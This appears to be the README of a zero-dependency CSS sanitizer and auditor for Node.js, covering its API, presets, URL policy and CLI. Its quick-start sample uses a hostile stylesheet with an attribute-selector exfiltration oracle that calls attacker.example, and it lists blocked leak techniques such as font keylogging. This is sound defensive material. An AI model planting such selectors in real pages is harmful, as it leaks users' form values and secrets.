# csscage

Zero-dependency CSS security sanitizer, exfiltration-oracle auditor and canonical serializer for Node.js.

csscage parses CSS with a dedicated iterative CSS Syntax Level 3 style tokenizer and rule parser. It does not sanitize by regular expressions. Escaped names are decoded before policy checks, comments are removed, unsafe constructs are dropped, and surviving CSS is serialized into a canonical form. Re-sanitizing canonical output is byte-for-byte idempotent.

## Install

`csscage` is not on npm yet, so install it from GitHub:

```sh
npm install --allow-git=root github:draarivpatel-ui/csscage
```

npm 12 and newer need `--allow-git=root` to install a package from GitHub. Add the line `allow-git=root` to your project's `.npmrc` so later `npm install` and `npm ci` runs work too.

Node.js 18 or newer is required. The package has no runtime or development dependencies.

## Quick start

```js
import { sanitizeCss, auditCss, sanitizeInlineStyle } from 'csscage';

const dirty = `
  .card { color: red; width: expression(alert(1)) }
  input[value^="s"] { background: url("https://attacker.example/collect") }
`;

const result = sanitizeCss(dirty);
console.log(result.css);
console.log(result.findings);

const report = auditCss(dirty);
if (!report.safe) console.error('unsafe CSS');

const inline = sanitizeInlineStyle('color: red; behavior: url(x.htc)');
console.log(inline.style);
```

CommonJS is supported:

```js
const { sanitizeCss } = require('csscage');
```

## Public API

### `sanitizeCss(input, options)`

Sanitizes a stylesheet and returns:

```js
{
  css,
  changed,
  strippedRules,
  strippedDeclarations,
  findings,
  stats
}
```

### `sanitizeInlineStyle(input, options)`

Sanitizes the contents of an HTML `style` attribute and returns the same shape with `style` instead of `css`.

### `auditCss(input, options)` and `auditInlineStyle(input, options)`

Runs the same parser and policy engine without needing the serialized output. Returns `{ safe, findings, stats }`.

### `isSafeCss`, `validateCss`, `isSafeInlineStyle`, `validateInlineStyle`

Boolean convenience wrappers around the auditors.

### `assertSafeCss` and `assertSafeInlineStyle`

Returns the audit report for safe input. Throws `CssCageError` with findings for unsafe input.

### `createCssPolicy(options)`

Validates options and returns a frozen complete policy. Unknown options and incorrect types throw `CssCageError` with code `CSSCAGE_INVALID_OPTIONS`.

## Presets

- `strict`: the default. No external URLs, no animations, no transforms, no generated content, no out-of-flow positioning, and restrictive selector rules.
- `inline`: intended for style attributes. No at-rules and the same restrictive overlay policy as `strict`.
- `theme`: permits common theme features such as media queries, keyframes, transforms, animations, generated content and limited positive or negative z-index values. External URLs remain disabled unless explicitly enabled.
- `email`: a narrow email-oriented subset with no at-rules, positioning, generated content, transforms, animations or pseudo-elements.

Example:

```js
const result = sanitizeCss(input, {
  preset: 'theme',
  scopeSelector: '.user-content'
});
```

## URL policy

By default every URL that can cause a resource load is removed. Only local fragment references such as `url("#shape")` survive.

External HTTPS URLs require both options:

```js
sanitizeCss(input, {
  allowExternalUrls: true,
  allowedUrlHosts: ['cdn.example.com']
});
```

Host matching is exact. Even an allowlisted host is rejected when it is loopback, private, link-local, multicast, documentation-range or otherwise non-global IP space. This includes cloud metadata addresses such as `169.254.169.254`. Credentials in URLs are rejected. `javascript:`, `vbscript:`, `data:` and non-HTTPS schemes are never allowed.

## Exfiltration-oracle protection

csscage blocks attribute selectors that inspect sensitive state, including:

- `value`, `name`, `href`, `src`, `srcset`, `srcdoc`, `action`, `formaction`, `poster`, `ping`, `data`, `content`, `nonce` and `style`
- every `data-*` attribute
- names containing token, csrf, secret, password, session, credential, auth or passkey material
- substring operators such as `^=`, `*=` and `$=` on those attributes

`attr()` is blocked. `@font-face` is always blocked, preventing unicode-range font keylogging and remote font tracking patterns. `@import`, `@namespace` and `@charset` are also blocked.

## Scope isolation

Set `scopeSelector` to prefix every surviving qualified selector:

```js
sanitizeCss(input, { scopeSelector: '.user-content' });
```

`.card, .note` becomes `.user-content .card,.user-content .note`. A selector that already starts with the scope is kept as it is, unless it goes on to a sibling of the scope element. Then it is prefixed too. Selectors targeting `html`, `body`, `head`, `:root`, `:host`, `::part` or `::slotted` are removed. Keyframe selectors are not scoped because they are animation timeline selectors rather than DOM selectors.

## CLI

The install puts the command in your project, not on your `PATH`. Put `npx --no` in front of it, for example `npx --no csscage audit input.css`.

```sh
csscage audit input.css
csscage sanitize input.css --out clean.css
csscage sanitize-style input.txt --preset inline
cat input.css | csscage audit - --json
```

Exit codes:

- `0`: input is safe after audit or no findings were produced during sanitization
- `1`: unsafe input or one or more findings
- `2`: CLI usage, input, output or option error

## Resource bounds and fail-closed behavior

The policy includes input bytes, output bytes, rule count, declaration count, selector length, nesting depth, numeric magnitude and finding count limits. The parser is iterative and does not use recursive descent for nested input. Control characters, bidirectional override controls and unpaired surrogates are rejected. A syntax error anywhere suppresses the whole output, and native CSS nesting counts as a syntax error here. When the finding cap is exceeded, csscage adds a sentinel finding and suppresses output fail-closed.

## Security model

csscage is a sanitizer for untrusted CSS, not a browser sandbox. It does not resolve DNS and cannot prevent DNS rebinding or a public host from changing content after approval. Prefer the default no-external-URL policy. Use `scopeSelector` when rendering user-controlled CSS inside an application. HTML embedding still needs correct contextual encoding outside the `<style>` or `style` CSS payload itself.

See `docs/THREAT_MODEL.md` and `SECURITY.md` before integrating.
